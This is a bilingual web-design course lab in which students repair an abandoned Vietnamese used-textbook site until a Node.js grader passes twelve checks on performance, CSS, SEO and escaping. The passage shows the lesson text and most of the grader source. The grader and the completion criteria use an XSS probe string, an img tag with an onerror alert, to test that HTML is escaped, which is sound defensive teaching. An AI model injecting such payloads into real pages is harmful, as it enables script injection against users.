<ul><li>Write a <code>node:test</code> test for your project's component function.</li><li>Deploy the upgraded version to GitHub Pages and check the preview card when sharing the link.</li></ul>
<h3>🧭 What this milestone means for each topic</h3>
<table><thead><tr><th>Topic</th><th>What you build now</th></tr></thead><tbody>
<tr><td>Personal portfolio</td><td>The list of projects you built goes to <code>du-an.json</code> and is drawn with fetch; each project page has its own title/OG so a shared link becomes a nice card when you submit a CV</td></tr>
<tr><td>University club page</td><td>The list of events/members goes to JSON; dark mode for people browsing at night; a sitemap for event pages</td></tr>
<tr><td>Coffee shop</td><td>The menu goes to <code>thuc-don.json</code> with prices formatted like "45.000 ₫"; dish photos have sizes (no layout jump on a weak network); the title carries the shop name + area</td></tr>
<tr><td>Product landing page</td><td>The hero image is the LCP image: sized, not lazy; correct Open Graph tags because the link will be shared a lot; call-to-action button contrast ≥ 4.5:1</td></tr>
<tr><td>Travel blog</td><td>The list of posts goes to JSON; every post has its own title/description, canonical and sitemap entry; many photos, so A3 is the focus</td></tr>
<tr><td>Self-chosen topic</td><td>Pick ONE data list of your topic for group D; groups A–C apply to every page</td></tr>
</tbody></table>
<div class="callout ok"><p><strong>🎯 Done when</strong></p><ul><li>The output <code>docs/sau.txt</code> shows a clearly higher score than <code>docs/truoc.txt</code> and every A–C check of the project PASSES (for any exception, the README states the code, the reason and how you verified it)</li><li>The Console of the main page is free of errors when served over <code>http://</code>; a "poisoned" book/dish name such as <code>&lt;img src=x onerror=alert(1)&gt;</code> appears as text and runs nothing</li><li>The log covers all four groups and Git has ≥ 4 matching commits</li></ul></div>
<h3>📤 Submit</h3>
<ul><li>repository link + commit/tag of this milestone</li><li>screenshots: grader output before and after, Console before and after</li></ul>
<p>Paste the repository link (and the commit or tag that completes this milestone) into the submission box below this lesson, tick the "Done when" items, then mark the milestone as done. Afterwards you can try the <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-7-quiz">advanced-part quiz (A.7)</a>.</p>
<p class="note-ct">To go further after this course: the course <a href="/academy/courses/front-end-web-development-with-react">FER202 — Front-End Web Development with React</a> and the course <a href="/courses/react/learn?lessonSlug=rx-1-3-danh-sach">React — lists and keys</a> turn your "draw one book" function into a real component. To understand the performance part of group A more deeply: web-foundations lessons <a href="/courses/web-foundations/learn?lessonSlug=wf-15-1-rendering-pipeline">15.1 — How the browser paints a page</a> and <a href="/courses/web-foundations/learn?lessonSlug=wf-14-4-performance">14.4 — Measuring performance</a>; the module/fetch foundations in <a href="/courses/web-foundations/learn?lessonSlug=wf-5-5-es-modules">5.5 — ES modules</a> and <a href="/courses/web-foundations/learn?lessonSlug=wf-5-4-fetch-apis">5.4 — fetch</a>; colour variables and dark mode in <a href="/courses/web-foundations/learn?lessonSlug=wf-12-4-tokens-theming">12.4 — Design tokens and light/dark mode</a>.</p>

<h3>Interviewers will ask</h3>
<ul>
<li><strong>Why does <code>defer</code> fix the <code>null</code> error?</strong> A plain script in <code>&lt;head&gt;</code> runs immediately, before the element it looks for has been parsed. With <code>defer</code>, an external script downloads in parallel and runs only after the HTML is parsed, when the element exists.</li>
<li><strong>Does <code>fetch</code> reject on a 404?</strong> No. The promise still fulfils with a <code>Response</code>; it rejects when no usable response arrives (network down, blocked by CORS…). You must check <code>res.ok</code> yourself.</li>
<li><strong>How do you stop XSS?</strong> Treat data as text: escape HTML characters before putting it into <code>innerHTML</code>, or create the element and assign <code>textContent</code>.</li>
</ul>

<h3>🎯 What exams usually ask</h3>
<div class="callout warn"><p>This lab goes <strong>beyond the syllabus</strong>. Below are only the Chapter 1–5 basics an exam may touch; this is not a prediction of the paper.</p></div>
<ul>
<li><strong>A script in <code>&lt;head&gt;</code> cannot find an element. Fix?</strong> Add <code>defer</code>, or place the script at the end of <code>&lt;body&gt;</code>.</li>
<li><strong>What is <code>alt</code> for?</strong> Replacement text for screen readers and for when the image fails to load. A purely decorative image gets <code>alt=""</code>.</li>
<li><strong>How many <code>h1</code> should a page have?</strong> Preferably exactly one, naming the main topic. It is good practice; two is not a syntax error.</li>
<li><strong><code>index.html</code> sits next to the <code>img/</code> folder. How do you write the image path and size?</strong> <code>&lt;img src="img/banner.svg" width="1200" height="400" alt="…"&gt;</code>: a relative path; <code>width</code>/<code>height</code> are numbers without "px" and let the browser reserve space.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Create the folder <code>lab-nang-cao</code>; copy <code>lib.mjs</code>, <code>03-kiem.mjs</code> and the starter site (<code>01-khoi-dau</code>, four files).</li>
<li>Run <code>node 03-kiem.mjs 01-khoi-dau</code> and write down the score (it must be 0/12). Open the page in Chrome, open the Console, find the <code>TypeError</code> line.</li>
<li>Do GROUP A only: add <code>defer</code>, change <code>left</code> to <code>transform</code> inside <code>@keyframes</code>, add width/height to the banner and remove <code>lazy</code>.</li>
<li>Run the grader again and compare with the result below.</li>
</ol>
<p><strong>Done when:</strong> the three lines A1, A2, A3 are all <code>ĐẠT</code> and the last line is <code>Điểm: 3/12</code> (the other groups are not done yet so they still show LỖI — that is correct).</p></div>
<div class="out">== Nhóm A — đường render (bài A.2)
ĐẠT A1 mọi &lt;script src&gt; có defer hoặc type="module" — 0/1 script chặn parser
ĐẠT A2 @keyframes không đổi thuộc tính gây layout (left/top/width/height/margin)
ĐẠT A3 mọi &lt;img&gt; có width+height; ảnh đầu trang không lazy — 0/1 ảnh thiếu kích thước; ảnh đầu lazy: không
…
Điểm: 3/12</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Lab</span><span class="v">a big practice task you do yourself from brief to submission, with a rubric; unlike a reading lesson you must type and run things.</span></div>
<div class="kv"><span class="k">Linter</span><span class="v">a program that reads code and reports rule violations; the grader 03-kiem.mjs is a small linter.</span></div>
<div class="kv"><span class="k">defer / module</span><span class="v">ways to load a script without blocking the browser from reading HTML; it runs after the page has been read.</span></div>
<div class="kv"><span class="k">CLS (Cumulative Layout Shift)</span><span class="v">measures content jumping around while loading; images with width/height reduce it.</span></div>
<div class="kv"><span class="k">Contrast ratio</span><span class="v">a number for how different text and background are; WCAG AA asks for ≥ 4.5:1 for normal text.</span></div>
<div class="kv"><span class="k">Canonical</span><span class="v">a link tag telling search engines the "original" URL of a page when several addresses lead to the same content.</span></div>
<div class="kv"><span class="k">Escape</span><span class="v">turning HTML special characters into entities (&lt; becomes &amp;lt;) so data always stays text.</span></div>
<div class="kv"><span class="k">Ticket / commit / PR</span><span class="v">a bug report / one recorded change in Git / a request to merge code so others can review it.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>When you inherit old code, MEASURE first (grader, Console, DevTools), fix ONE group, measure again — no guessing, no fixing everything in one sweep.</li>
<li>Group A: scripts with <code>defer</code>/module, animation with <code>transform</code>, images with width/height and a first image that is not lazy.</li>
<li>Group B: colours by role through CSS variables, dark mode with <code>prefers-color-scheme</code>, text contrast ≥ 4.5:1 computed with a formula.</li>
<li>Group C: a specific title/description, one h1, meaningful links and alt, canonical + Open Graph + robots.txt + sitemap.xml.</li>
<li>Group D: module + JSON + fetch (check <code>res.ok</code>), and every piece of text from data must be escaped before it enters HTML to stop XSS.</li>
<li>A green grader is not the finish line: real readers and Lighthouse are the last ruler; then you apply the same routine to your own project.</li>
</ul>

<h3>📚 Sources</h3>
<a class="link-card" href="https://web.dev/articles/vitals" target="_blank" rel="noopener"><span class="lc-ico">⚡</span><span class="lc-body"><span class="lc-title">web.dev — Core Web Vitals</span><span class="lc-sub">Explains LCP, INP, CLS and how to measure them; the base for group A.</span></span></a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Modules" target="_blank" rel="noopener"><span class="lc-ico">📜</span><span class="lc-body"><span class="lc-title">MDN — JavaScript modules</span><span class="lc-sub">import/export, type="module" and common errors; the base for group D.</span></span></a>
<a class="link-card" href="https://developers.google.com/search/docs/fundamentals/seo-starter-guide" target="_blank" rel="noopener"><span class="lc-ico">🔎</span><span class="lc-body"><span class="lc-title">Google — SEO Starter Guide</span><span class="lc-sub">Official guidance on titles, descriptions, URLs and content; the base for group C.</span></span></a>
<a class="link-card" href="https://developer.chrome.com/docs/lighthouse/overview" target="_blank" rel="noopener"><span class="lc-ico">🏮</span><span class="lc-body"><span class="lc-title">Chrome — Lighthouse overview</span><span class="lc-sub">How to run Lighthouse for the before/after in your log and project milestone.</span></span></a>
</div>
<div class="ml-vi">
<span class="eyebrow">WED201c · Nâng cao · Bài A.6 · 🧪 Lab nâng cao + 🛠 Mốc dự án (nâng cấp dự án)</span>
<h2>Nhận một site cũ đầy lỗi, đo từng lỗi bằng máy, sửa cho tới khi bộ chấm xanh 12/12 — rồi dùng đúng quy trình ấy để nâng cấp dự án của chính bạn</h2>
<p class="lead">Bốn bài A.2–A.5 dạy từng mảnh: trình duyệt vẽ trang thế nào, CSS hiện đại, SEO và tốc độ, module + fetch. Bài này ghép cả bốn thành MỘT việc thật: nhận lại một site do người khác bỏ dở (giống ngày đầu OJT — on-the-job training, thực tập tại doanh nghiệp), đo lỗi bằng máy, sửa từng nhóm, đo lại. Xong lab, bạn mang đúng quy trình đó về nâng cấp dự án xuyên suốt của mình ở phần 🛠 Mốc dự án.</p>

<h3>Bài này nằm ở đâu trong môn (và vì sao đáng làm)</h3>
<div class="callout ok"><p><strong>Phần này vượt giáo trình Coursera.</strong> Không có module nào dạy đúng nội dung này; gần nhất là MOOC 4 – Module 4 "Experiment!" (thử nghiệm, kiểm tra; buổi 9) và MOOC 5 – Capstone, các module kiểm chuẩn – chấm chéo – sửa – nộp (buổi 12). Đề thi TE và PE vẫn xoay quanh Chương 1–5, nên lab này KHÔNG phải kiến thức để thi. Nó rèn thứ mà đề PE 120 phút và công việc thật đều cần: <strong>nhận mã không phải của mình, tìm lỗi bằng cách đo thay vì đoán, sửa từng nhóm rồi đo lại</strong>.</p></div>
<p>Bạn sẽ dùng lại bốn bài vừa học, nên mỗi nhóm lỗi dưới đây có ghi bài cần xem lại. Lab này cùng "giọng" với <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-6-lab">Lab chương 4</a> (cứu một trang hỏng trên điện thoại): nhận mã cũ → đo → sửa → đo lại. Khác ở chỗ lần này lỗi nằm ở bốn tầng: đường render, CSS, SEO, JavaScript.</p>

<h3>Tình huống: nhận lại site sinh viên bỏ dở</h3>
<p>Một anh khoá trên dựng "Chợ sách cũ Hoà Lạc" — nơi sinh viên đăng bán giáo trình cũ — rồi đi thực tập, để lại thư mục mã và một danh sách phàn nàn (ticket — phiếu báo lỗi, thứ mà ở công ty bạn sẽ nhận hằng ngày). Bạn nhận lại. Danh sách như sau:</p>
<table><thead><tr><th>Người dùng nói</th><th>Bạn thấy gì</th><th>Nhóm</th></tr></thead><tbody>
<tr><td>"Mở lên danh sách sách trống trơn."</td><td>Console (bảng báo lỗi của trình duyệt) có dòng đỏ; thẻ script đặt ở đầu trang, không có defer</td><td>A</td></tr>
<tr><td>"Dòng 'Mới' trượt giật; banner tải xong thì chữ bị đẩy nhảy xuống."</td><td>animation đổi <code>left</code>; ảnh banner không có width/height, lại bị đặt lazy</td><td>A</td></tr>
<tr><td>"Buổi tối mở trang chói mắt, chữ xám nhìn không rõ."</td><td>màu cứng khắp CSS, không chế độ tối, tương phản thấp</td><td>B</td></tr>
<tr><td>"Dán link vào Zalo/Facebook chỉ hiện chữ 'Trang chủ', không ảnh."</td><td>title quá chung, không description, không thẻ Open Graph</td><td>C</td></tr>
<tr><td>"Google không hiểu trang này nói về gì."</td><td>hai thẻ h1, liên kết "bấm vào đây", ảnh alt rỗng, thiếu canonical/robots/sitemap</td><td>C</td></tr>
<tr><td>"Có người đặt tên sách kỳ quặc rồi trang chạy lệnh lạ."</td><td>mã nối chuỗi vào innerHTML; dữ liệu nằm cứng trong một tệp JS toàn biến toàn cục</td><td>D</td></tr>
</tbody></table>
<div class="note-ct"><strong>Ở công ty làm thế nào:</strong> bạn không "sửa hết một lượt". Mỗi nhóm lỗi là một commit (một lần ghi lại thay đổi trong Git) với thông điệp rõ, kèm số đo trước/sau; cả loạt thành một pull request (đề nghị gộp mã) để người khác soát. Lab này tập đúng nhịp đó: đo → sửa MỘT nhóm → đo lại → commit.</div>
<p><strong>Đề bài:</strong> sửa site tới khi bộ chấm <code>03-kiem.mjs</code> cho <strong>12/12</strong>. Được sửa mọi tệp trong thư mục site; KHÔNG được sửa bộ chấm. Rồi viết nhật ký sửa lỗi và làm phần Mốc dự án ở cuối bài.</p>

<h3>Bản đồ lab: bốn nhóm lỗi A–D, mỗi nhóm là một bài của chương này</h3>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">A</span><div class="lz-nbody"><div class="lz-ntitle">Nhóm A — đường render (bài A.2)</div><div class="lz-nsub">Script chặn parser (parser = bộ đọc HTML của trình duyệt); animation đổi thuộc tính gây layout (layout = bước đo vị trí, kích thước từng hộp); ảnh không giữ chỗ nên trang nhảy (CLS).</div></div></div>
<div class="lz-node"><span class="lz-badge">B</span><div class="lz-nbody"><div class="lz-ntitle">Nhóm B — CSS hiện đại (bài A.3)</div><div class="lz-nsub">Màu cứng lặp khắp nơi → biến CSS (custom properties); thêm chế độ tối; kiểm tỉ lệ tương phản (contrast ratio) bằng công thức, không bằng mắt.</div></div></div>
<div class="lz-node"><span class="lz-badge">C</span><div class="lz-nbody"><div class="lz-ntitle">Nhóm C — SEO và chia sẻ (bài A.4)</div><div class="lz-nsub">title/description, một h1, chữ liên kết và alt có nghĩa, canonical, Open Graph, robots.txt, sitemap.xml.</div></div></div>
<div class="lz-node"><span class="lz-badge">D</span><div class="lz-nbody"><div class="lz-ntitle">Nhóm D — module, fetch, thành phần (bài A.5)</div><div class="lz-nsub">Tách mã thành tệp module; dữ liệu ra tệp JSON, lấy bằng fetch; hàm vẽ một quyển sách có thoát ký tự HTML để chặn XSS (XSS = kẻ xấu chèn mã vào trang của bạn).</div></div></div>
</div>
<p>Bộ chấm có 12 phép kiểm, mỗi phép một dòng <code>ĐẠT</code> hoặc <code>LỖI</code>:</p>
<table><thead><tr><th>Mã</th><th>Bài</th><th>Phép kiểm</th></tr></thead><tbody>
<tr><td>A1</td><td>A.2</td><td>mọi <code>&lt;script src&gt;</code> có <code>defer</code> hoặc <code>type="module"</code></td></tr>
<tr><td>A2</td><td>A.2</td><td><code>@keyframes</code> không đổi left/top/width/height/margin</td></tr>
<tr><td>A3</td><td>A.2</td><td>mọi <code>&lt;img&gt;</code> có width + height; ảnh đầu trang không lazy</td></tr>
<tr><td>B1</td><td>A.3</td><td>màu đi qua biến CSS, không còn mã hex ngoài chỗ khai biến</td></tr>
<tr><td>B2</td><td>A.3</td><td>có <code>color-scheme</code> và <code>@media (prefers-color-scheme: dark)</code></td></tr>
<tr><td>B3</td><td>A.3</td><td>tương phản chữ ≥ 4,5:1 ở cả chế độ sáng và tối (3 cặp màu)</td></tr>
<tr><td>C1</td><td>A.4</td><td><code>lang</code> + title cụ thể (10–60 ký tự) + description (70–160 ký tự)</td></tr>
<tr><td>C2</td><td>A.4</td><td>đúng 1 h1; chữ liên kết có nghĩa; mọi ảnh có alt không rỗng</td></tr>
<tr><td>C3</td><td>A.4</td><td>canonical + 4 thẻ Open Graph + robots.txt + sitemap.xml</td></tr>
<tr><td>D1</td><td>A.5</td><td><code>main.js</code> nạp bằng module, có <code>import</code>, không còn <code>var</code></td></tr>
<tr><td>D2</td><td>A.5</td><td>dữ liệu ở <code>data/sach.json</code>; <code>main.js</code> dùng <code>fetch</code> và kiểm <code>res.ok</code></td></tr>
<tr><td>D3</td><td>A.5</td><td>bộ chấm CHẠY THẬT <code>renderSach</code> và <code>dinhDangGia</code> của bạn</td></tr>
</tbody></table>
<p><strong>Liên tưởng đời thường:</strong> giống đi khám bệnh — đo trước, chữa từng bệnh, rồi tái khám. Uống bốn thứ thuốc một lúc thì khỏi cũng không biết thứ nào có tác dụng, mệt thêm cũng không biết thứ nào gây ra.</p>
<p>Quy trình cho cả lab — cũng là quy trình bạn dùng ở công ty:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Đo</span><span class="lz-d">Chạy bộ chấm hoặc mở DevTools; ghi con số xuống, đừng đoán.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Tìm nguyên nhân</span><span class="lz-d">Console báo dòng nào? Rule CSS nào đang thắng? Dòng LỖI nói thiếu gì?</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Sửa MỘT nhóm</span><span class="lz-d">Một nhóm, một lần sửa, một commit — để lỗi mới lộ ra còn biết do đâu.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Đo lại</span><span class="lz-d">Điểm tăng và không nhóm nào tụt thì mới sang nhóm kế.</span></div>
</div>

<h3>Bước 0 — Chuẩn bị thư mục và công cụ</h3>
<p>Cần <strong>VS Code</strong>, <strong>Google Chrome</strong> và <strong>Node.js</strong> (gõ <code>node -v</code> trong Terminal; từ phiên bản 18 trở lên đều chạy; bài này đã chạy thật trên Node 26). Tạo thư mục <code>lab-nang-cao</code> theo sơ đồ dưới rồi chép từng tệp từ các khối mã (tên tệp ghi ngay trên khối). Lưu mọi tệp dạng <strong>UTF-8</strong> để chữ có dấu không vỡ.</p>
<pre><code class="language-text">lab-nang-cao/
  lib.mjs               (hàm tính tỉ lệ tương phản)
  03-kiem.mjs           (BỘ CHẤM 12 phép kiểm — không sửa)
  04-serve.mjs          (máy chủ tí hon để chạy module và fetch)
  05-thu-may-chu.mjs    (thử máy chủ)
  06-tuong-phan.mjs     (in tỉ lệ tương phản các cặp màu)
  06a-thu-mau.mjs       (thử MỘT cặp màu — dùng ngay ở nhóm B)
  07-render-demo.mjs    (so sánh hai cách vẽ danh sách)
  01-khoi-dau/          (BẠN SỬA Ở ĐÂY: site cũ đầy lỗi)
    index.html
    css/style.css
    js/app.js
    img/banner.svg
  02-loi-giai/          (lời giải: chỉ mở khi đã làm xong)</code></pre>
<div class="callout warn"><p>Chỉ thư mục <code>01-khoi-dau</code> bạn tạo ngay. <code>02-loi-giai</code> ở cuối bài; các tệp 04, 05, 06, 07 dùng để quan sát lời giải nên chép khi tới phần đó (riêng <code>06a-thu-mau.mjs</code> dùng ngay ở nhóm B). Đừng mở lời giải sớm: cái bạn cần luyện là cách TÌM lỗi, không phải đáp án.</p></div>
<p>Tệp thứ nhất là hàm tính tỉ lệ tương phản (bộ chấm và bài tập màu đều dùng):</p>
<pre><code class="language-javascript"><span class="tok-comment">// lib.mjs — hai hàm nhỏ dùng chung: đổi màu hex ra độ sáng, và tính tỉ lệ tương phản WCAG.</span>
<span class="tok-comment">// Công thức WCAG: L = 0.2126 R + 0.7152 G + 0.0722 B (sau khi tuyến tính hoá);</span>
<span class="tok-comment">// tỉ lệ = (L sáng + 0.05) / (L tối + 0.05). Chữ thường cần &gt;= 4.5 (mức AA).</span>
export function doSang(hex) {
  const n = parseInt(hex.slice(1), 16);
  const [r, g, b] = [(n &gt;&gt; 16) &amp; 255, (n &gt;&gt; 8) &amp; 255, n &amp; 255].map((v) =&gt; {
    v /= 255;
    return v &lt;= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4;
  });
  return 0.2126 * r + 0.7152 * g + 0.0722 * b;
}

export function tuongPhan(hexA, hexB) {
  const [sang, toi] = [doSang(hexA), doSang(hexB)].sort((x, y) =&gt; y - x);
  return (sang + 0.05) / (toi + 0.05);
}</code></pre>
<p>Tệp thứ hai là <strong>bộ chấm</strong>. Đọc nó như đọc một đoạn mã bình thường: mỗi phép kiểm là một lời gọi <code>kiem(...)</code> — đây cũng chính là cách các công cụ kiểm chuẩn thật (linter) hoạt động, chỉ khác là chúng xịn hơn.</p>
<pre><code class="language-javascript"><span class="tok-comment">// 03-kiem.mjs — bộ chấm cho lab nâng cao: 12 phép kiểm, chia 4 nhóm A–D (mỗi nhóm một bài của chương 7).</span>
<span class="tok-comment">// Chạy:  node 03-kiem.mjs 01-khoi-dau      (hoặc thư mục site của bạn)</span>
<span class="tok-comment">// Đây là "linter nhỏ" đọc tệp bằng regex — đủ cho lab, KHÔNG thay Lighthouse hay W3C Validator.</span>
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { tuongPhan } from './lib.mjs';

const goc = path.resolve(process.argv[2] ?? '.');
const doc = (f) =&gt; { try { return fs.readFileSync(path.join(goc, f), 'utf8'); } catch { return null; } };
const html = doc('index.html') ?? '';
const css = doc('css/style.css') ?? '';
let dat = 0, tong = 0;

function kiem(ma, ten, ok, chiTiet = '') {
  tong++; if (ok) dat++;
  console.log(&#96;&#36;{ok ? 'ĐẠT' : 'LỖI'} &#36;{ma} &#36;{ten}&#36;{chiTiet ? ' — ' + chiTiet : ''}&#96;);
}
function khoiBlock(text, tuKhoa) { <span class="tok-comment">// lấy nội dung trong cặp { } sau mỗi lần gặp tuKhoa</span>
  const kq = [];
  for (const m of text.matchAll(tuKhoa)) {
    let d = 1, i = m.index + m[0].length;
    const dau = i;
    while (i &lt; text.length &amp;&amp; d &gt; 0) { if (text[i] === '{') d++; else if (text[i] === '}') d--; i++; }
    kq.push(text.slice(dau, i - 1));
  }
  return kq;
}
function docBien(text) {
  const v = {};
  for (const m of text.matchAll(/--([&#92;w-]+)&#92;s*:&#92;s*(#[0-9a-f]{6})&#92;b/gi)) v[m[1]] = m[2];
  return v;
}

console.log(&#96;Chấm thư mục: &#36;{path.basename(goc)}&#96;);

console.log('== Nhóm A — đường render (bài A.2)');
const scripts = [...html.matchAll(/&lt;script&#92;b([^&gt;]*)&gt;/gi)].map((m) =&gt; m[1]).filter((a) =&gt; /&#92;bsrc=/.test(a));
const chan = scripts.filter((a) =&gt; !/&#92;bdefer&#92;b|type="module"/.test(a));
kiem('A1', 'mọi &lt;script src&gt; có defer hoặc type="module"', scripts.length &gt; 0 &amp;&amp; chan.length === 0, &#96;&#36;{chan.length}/&#36;{scripts.length} script chặn parser&#96;);
const keyframes = khoiBlock(css, /@keyframes&#92;s+[&#92;w-]+&#92;s*&#92;{/g).join('&#92;n');
const dungLayout = [...new Set([...keyframes.matchAll(/&#92;b(left|top|right|bottom|width|height|margin[&#92;w-]*)&#92;s*:/g)].map((m) =&gt; m[1]))];
kiem('A2', '@keyframes không đổi thuộc tính gây layout (left/top/width/height/margin)', dungLayout.length === 0, dungLayout.length ? 'đang đổi: ' + dungLayout.join(', ') : '');
const imgs = html.match(/&lt;img&#92;b[^&gt;]*&gt;/gi) ?? [];
const thieuCo = imgs.filter((t) =&gt; !(/&#92;bwidth="/.test(t) &amp;&amp; /&#92;bheight="/.test(t))).length;
const lazyDau = imgs.length &gt; 0 &amp;&amp; /loading="lazy"/.test(imgs[0]);
kiem('A3', 'mọi &lt;img&gt; có width+height; ảnh đầu trang không lazy', thieuCo === 0 &amp;&amp; !lazyDau, &#96;&#36;{thieuCo}/&#36;{imgs.length} ảnh thiếu kích thước; ảnh đầu lazy: &#36;{lazyDau ? 'có' : 'không'}&#96;);

console.log('== Nhóm B — CSS hiện đại (bài A.3)');
const hexNgoai = css.split('&#92;n').filter((l) =&gt; /#[0-9a-f]{3,8}&#92;b/i.test(l) &amp;&amp; !/^&#92;s*--[&#92;w-]+&#92;s*:/.test(l)).length;
const soVar = (css.match(/var&#92;(--/g) ?? []).length;
kiem('B1', 'màu đi qua biến CSS (không còn mã hex ngoài chỗ khai biến)', hexNgoai === 0 &amp;&amp; soVar &gt;= 6, &#96;&#36;{hexNgoai} dòng còn hex trần, &#36;{soVar} lần dùng var(--…)&#96;);
kiem('B2', 'có chế độ tối: color-scheme + @media (prefers-color-scheme: dark)', /color-scheme:&#92;s*light dark/.test(css) &amp;&amp; /@media&#92;s*&#92;(prefers-color-scheme:&#92;s*dark&#92;)/.test(css));
const viTriToi = css.search(/@media&#92;s*&#92;(prefers-color-scheme:&#92;s*dark&#92;)/);
const sang = docBien(viTriToi &lt; 0 ? css : css.slice(0, viTriToi));
const toi = { ...sang, ...(viTriToi &lt; 0 ? {} : docBien(css.slice(viTriToi))) };
const capMau = [['chu', 'nen'], ['link', 'nen'], ['chu-nhan', 'nhan']];
let thapNhat = Infinity, thieuBien = false;
for (const che of [sang, toi]) for (const [a, b] of capMau) {
  if (!che[a] || !che[b]) { thieuBien = true; continue; }
  thapNhat = Math.min(thapNhat, tuongPhan(che[a], che[b]));
}
kiem('B3', 'tương phản chữ ≥ 4.5:1 ở cả hai chế độ (3 cặp màu)', !thieuBien &amp;&amp; thapNhat &gt;= 4.5, thieuBien ? 'thiếu biến --chu/--nen/--link/--chu-nhan/--nhan' : &#96;cặp thấp nhất &#36;{thapNhat.toFixed(2)}:1&#96;);

console.log('== Nhóm C — SEO và chia sẻ (bài A.4)');
const title = (html.match(/&lt;title&gt;([&#92;s&#92;S]*?)&lt;&#92;/title&gt;/i) ?? [])[1]?.trim() ?? '';
const mota = (html.match(/&lt;meta[^&gt;]*name="description"[^&gt;]*content="([^"]*)"/i) ?? [])[1] ?? '';
const chungChung = ['trang chủ', 'home', 'untitled', 'document'].includes(title.toLowerCase());
const okLang = /&lt;html[^&gt;]*&#92;blang="[a-z-]+"/i.test(html);
kiem('C1', 'lang + title cụ thể (10–60 ký tự) + description (70–160 ký tự)', okLang &amp;&amp; !chungChung &amp;&amp; title.length &gt;= 10 &amp;&amp; title.length &lt;= 60 &amp;&amp; mota.length &gt;= 70 &amp;&amp; mota.length &lt;= 160,
  &#96;lang &#36;{okLang ? 'có' : 'thiếu'}, title &#36;{title.length} ký tự, description &#36;{mota.length} ký tự&#96;);
const h1 = (html.match(/&lt;h1[&#92;s&gt;]/gi) ?? []).length;
const chuLienKet = [...html.matchAll(/&lt;a&#92;b[^&gt;]*&gt;([&#92;s&#92;S]*?)&lt;&#92;/a&gt;/gi)].map((m) =&gt; m[1].trim().toLowerCase());
const xau = chuLienKet.filter((t) =&gt; ['bấm vào đây', 'click here', 'xem thêm', 'tại đây'].includes(t));
const altRong = imgs.filter((t) =&gt; !/&#92;balt="[^"]+"/.test(t)).length;
kiem('C2', 'đúng 1 h1, chữ liên kết có nghĩa, mọi ảnh có alt không rỗng', h1 === 1 &amp;&amp; xau.length === 0 &amp;&amp; altRong === 0, &#96;&#36;{h1} h1, &#36;{xau.length} liên kết chữ xấu, &#36;{altRong} ảnh thiếu alt&#96;);
const og = ['og:title', 'og:type', 'og:url', 'og:image'].filter((p) =&gt; !html.includes(&#96;property="&#36;{p}"&#96;));
const ogAnhTuyetDoi = /property="og:image"&#92;s+content="https?:&#92;/&#92;//.test(html);
const robots = doc('robots.txt') ?? '', sitemap = doc('sitemap.xml') ?? '';
const okCanon = /&lt;link[^&gt;]*rel="canonical"[^&gt;]*href="https?:&#92;/&#92;//.test(html);
const okRobots = /User-agent:/i.test(robots) &amp;&amp; /^Sitemap:&#92;s*https?:&#92;/&#92;//im.test(robots);
const okSitemap = /&lt;urlset[&#92;s&gt;]/.test(sitemap) &amp;&amp; /&lt;loc&gt;https?:&#92;/&#92;//.test(sitemap);
kiem('C3', 'canonical + 4 thẻ Open Graph (ảnh URL tuyệt đối) + robots.txt + sitemap.xml', okCanon &amp;&amp; og.length === 0 &amp;&amp; ogAnhTuyetDoi &amp;&amp; okRobots &amp;&amp; okSitemap,
  &#96;canonical &#36;{okCanon ? 'có' : 'thiếu'}; OG thiếu: &#36;{og.length ? og.join(',') : 'không'}; robots &#36;{okRobots ? 'ổn' : 'thiếu/sai'}; sitemap &#36;{okSitemap ? 'ổn' : 'thiếu/sai'}&#96;);

console.log('== Nhóm D — module, fetch, thành phần (bài A.5)');
const main = doc('js/main.js') ?? '';
const jsTep = fs.existsSync(path.join(goc, 'js')) ? fs.readdirSync(path.join(goc, 'js')).filter((f) =&gt; f.endsWith('.js')) : [];
const coVar = jsTep.filter((f) =&gt; /&#92;bvar&#92;s/.test(doc('js/' + f)));
const okModule = /&lt;script[^&gt;]*type="module"[^&gt;]*src="js&#92;/main&#92;.js"/.test(html) &amp;&amp; /^&#92;s*import&#92;s/m.test(main);
kiem('D1', 'main.js nạp bằng type="module", có import, không còn var', okModule &amp;&amp; coVar.length === 0, &#96;module &#36;{okModule ? 'ổn' : 'thiếu'}; tệp còn var: &#36;{coVar.join(', ') || 'không'}&#96;);
let mang = null;
try { mang = JSON.parse(doc('data/sach.json')); } catch { /* để mang = null */ }
const okDuLieu = Array.isArray(mang) &amp;&amp; mang.length &gt; 0 &amp;&amp; mang.every((s) =&gt; typeof s.ten === 'string' &amp;&amp; typeof s.gia === 'number' &amp;&amp; typeof s.nguoiBan === 'string');
kiem('D2', 'dữ liệu ở data/sach.json hợp lệ; main.js dùng fetch và kiểm res.ok', okDuLieu &amp;&amp; /&#92;bfetch&#92;(/.test(main) &amp;&amp; /&#92;.ok&#92;b/.test(main), &#96;json &#36;{okDuLieu ? 'hợp lệ' : 'thiếu/sai'}; fetch &#36;{/&#92;bfetch&#92;(/.test(main) ? 'có' : 'không'}; .ok &#36;{/&#92;.ok&#92;b/.test(main) ? 'có' : 'không'}&#96;);
let chiTietD3 = '';
let okD3 = false;
try {
  const { renderSach } = await import(pathToFileURL(path.join(goc, 'js/sach-card.js')).href);
  const { dinhDangGia } = await import(pathToFileURL(path.join(goc, 'js/format.js')).href);
  const kq = renderSach({ ten: '&lt;img src=x onerror=alert(1)&gt;', gia: 45000, nguoiBan: 'A' });
  const sach = !kq.includes('&lt;img') &amp;&amp; kq.includes('&amp;lt;img');
  const gia = dinhDangGia(45000) === '45.000 ₫';
  okD3 = sach &amp;&amp; gia;
